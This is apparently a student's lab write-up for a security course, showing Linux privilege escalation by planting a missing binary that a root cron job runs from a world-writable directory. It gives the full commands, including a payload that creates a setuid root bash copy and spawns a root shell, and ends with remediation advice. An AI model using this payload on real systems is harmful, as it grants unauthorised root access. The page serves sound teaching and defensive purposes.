## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-7-%E2%80%90-Linux-Privilege-Escalation)

# Discovery
<img width="682" height="197" alt="image" src="https://github.com/user-attachments/assets/dd631605-e725-4d01-bfca-de22872de1e3" />

```
cat /etc/cron.d/lab-agent        # */5 * * * * root /opt/lab/bin/agent
*/5 * * * * root /opt/lab/bin/agent

ls -la /opt/lab/bin/agent        # No such file or directory
ls: cannot access '/opt/lab/bin/agent': No such file or directory

ls -ld /opt/lab/bin              # drwxrwxrwx → I can CREATE it
drwxrwxrwx 2 root root 4096 Mar  5 09:12 /opt/lab/bin
```

<img width="624" height="184" alt="image" src="https://github.com/user-attachments/assets/c9d23be1-172d-4cb1-9783-6a7206d5cfc4" />

***

| Command | Output | 
| - | - | 
| `cat /etc/cron.d/lab-agent` | shows root's schedule pointing at a binary name. | 
| `ls -la /opt/lab/bin/agent` |  asks about the file itself. The error No such file or directory is the finding: root will run a name that is not there | 
| `ls -ld /opt/lab/bin` |  the -d flag shows the directory's own attributes instead of listing what is inside it. drwxrwxrwx = you may create files here. | 

* Attackers watch for cron (and systemd) references to nonexistent files in writable locations - the dangling reference is the invitation.

# Exploitation
<img width="686" height="203" alt="image" src="https://github.com/user-attachments/assets/2a59e261-081d-42df-ab60-e66f7c64e0c6" />

Step 1: Create the file the scheduler expects. 
* The heredoc (cat > file <<'EOF') creates /opt/lab/bin/agent and fills it with the payload; the quotes in 'EOF' keep the shell from touching $ signs inside.

```
cat > /opt/lab/bin/agent <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
chmod +x /opt/lab/bin/agent
```

<img width="501" height="146" alt="image" src="https://github.com/user-attachments/assets/3f6aa2cb-bd0f-488b-8c68-837b1f172afc" />

***

* The payload lines are the same single-shot pair as V1: cp /bin/bash /tmp/rootshell and chmod u+s /tmp/rootshell.

| Command | Output | 
| - | - | 
| `chmod +x /opt/lab/bin/agent` | unlike V3, this file is brand new and starts with no execute bit. +x adds execute permission, and cron refuses to run a non-executable file. | 

## Step 2: Wait ≤5 minutes for the */5 cron schedule, then:
```
/tmp/rootshell -p    # bash keeps euid 0 with -p
id                   # uid=0(root)
uid=0(root) gid=0(root) groups=0(root)
```
<img width="669" height="110" alt="image" src="https://github.com/user-attachments/assets/90261b51-5c66-41e7-9f08-30c3e4de99cc" />

## Proof
* id prints uid=0(root); the fire-and-forget variant id > /tmp/pwned_4 produces a root-owned /tmp/pwned_4 you can confirm with ls -la /tmp/pwned_4.

<img width="699" height="228" alt="image" src="https://github.com/user-attachments/assets/cfb46fe3-07bc-4099-80e4-3533e6827448" />

## Remediation
* Every binary referenced by cron must live in a root-only-writable directory, and monitoring should alert on schedule entries that reference missing files - a dangling reference is a live risk, not a typo.











